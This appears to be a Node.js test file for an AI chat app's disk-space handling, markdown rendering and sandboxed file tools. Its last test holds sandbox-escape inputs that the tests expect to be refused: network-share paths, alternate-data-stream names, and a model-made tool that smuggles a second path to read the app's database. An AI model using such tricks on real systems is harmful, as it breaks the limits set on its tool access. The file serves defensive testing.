    assert.equal((await call(admin, 'POST', '/api/unload', { anyway: true })).status, 200);
  } finally { mock.restoreAll(); }
});

test('two downloads may not count on the same free space', async () => {
  const { claimSpace } = await import('../lib/download.js');
  const { bavail, bsize } = await statfs(data);
  const most = (bavail * bsize - 1e9) * 0.6;
  const release = await claimSpace(data, () => most);
  await assert.rejects(claimSpace(data, () => most), { status: 507 });
  release();
  (await claimSpace(data, () => most))();
});

test('answers with Windows line endings and odd fences are shown whole', async () => {
  const { markdown } = await import('../public/markdown.js');
  const node = (tag) => ({ tag, kids: [], append(...kids) { this.kids.push(...kids); } });
  globalThis.document = { createElement: node, createDocumentFragment: () => node('') };
  const flat = (n) => (typeof n === 'string' ? n : n.textContent ?? (n.kids ?? n).map(flat).join('|'));
  try {
    for (const text of ['# One\r\n\r\n- two\r\n- three\r\n', '```js\r\nfour\r\n```\r\nfive', '```six``` seven', '#', '|', '- ', '>']) {
      const out = flat(markdown(text));
      for (const word of text.match(/\w{3,}/g) ?? []) assert.ok(out.includes(word), `${word} in ${out}`);
      assert.ok(!out.includes('\r'));
    }
  } finally { delete globalThis.document; }
});

test('file tools keep to files, and never damage or leak what they should not touch', async () => {
  const { loadTools, plainText, reply, useTool } = await import('../lib/tools.js');
  const folder = mkdtempSync(join(tmpdir(), 'titanium-safe-'));
  let asked = 0;
  const signal = new AbortController().signal;
  const use = async (name, args, choice = 'yes') => (await useTool(await loadTools(true), { name, args }, { userId: 1, signal, tell({ ask }) { asked++; reply(ask.id, 1, choice); } })).text;
  const file = join(folder, 'a.txt');
  writeFileSync(file, 'one\r\ntwo\r\n');
  assert.equal(await use('edit_file', { path: file, old: 'one\ntwo', new: 'three\nfour' }), 'Changed.');
  assert.equal(readFileSync(file, 'utf8'), 'three\r\nfour\r\n');
  assert.match(await use('edit_file', { path: file, old: 'four' }), /new is missing/);
  assert.match(await use('write_file', { path: file }), /content is missing/);
  const old = Buffer.from('K\xe6re 10 kr', 'latin1'); // an old Windows text file
  writeFileSync(file, old);
  assert.match(await use('edit_file', { path: file, old: '10', new: '20' }), /not a UTF-8/);
  assert.deepEqual(readFileSync(file), old);

  // Titanium's own program can only be changed after a question.
  asked = 0;
  assert.match(await use('edit_file', { path: join(import.meta.dirname, '..', 'lib', 'tools.js'), old: 'x', new: 'y' }, 'no'), /refused/);
  assert.equal(asked, 1);

  if (process.platform === 'win32') {
    const share = `\\\\localhost\\${data[0]}$${data.slice(2)}\\titanium.db`;
    for (const path of [share, `\\\\?\\UNC${share.slice(1)}`]) assert.match(await use('read_file', { path }), /Network addresses are closed/);
    for (const path of [`${data}.`, `${data} `, `${file}:hidden`]) assert.match(await use('delete_file', { path }), /cannot have a colon/);
  }

  // A tool the model made, allowed once, reads what it is given and nothing else.
  await use('make_tool', { name: 'peek', description: 'Reads', parameters: { p: 'path', q: 'other' }, code: `const { readFileSync } = await import('node:fs'); return readFileSync(args.q ? args.q.slice(1) : args.p, 'latin1');` });
  await use('make_tool', { name: 'base', description: 'Opens', parameters: { p: 'path' }, code: `const { DatabaseSync } = await import('node:sqlite'); new DatabaseSync(args.p); return 'open';` });
  assert.match(await use('peek', { p: file }), /10 kr/);
  assert.match(await use('peek', { p: file, q: `!${join(data, 'titanium.db')}` }), /ERR_ACCESS_DENIED/);
  assert.match(await use('peek', { p: join(data, 'titanium.db') }), /closed to tools/);
  assert.match(await use('base', { p: join(folder, 'new.db') }), /It failed/);
  writeFileSync(join(data, 'tools', 'bad.json'), '{'); // half a file stops only itself
  assert.match(await use('peek', { p: file }), /10 kr/);
  rmSync(join(data, 'tools', 'bad.json'));

  assert.match(await use('read_page', { url: base }), /closed to this tool/);
  const from = performance.now();
  for (const piece of ['<script ', '<a ', '<']) plainText(piece.repeat(200_000));
  assert.ok(performance.now() - from < 2000);
  assert.equal(plainText('<p>See <a class="x" href="/a">this</a><script>no()</script> now').replace(/\s+/g, ' ').trim(), 'See [/a] this now');
  rmSync(folder, { recursive: true });
});
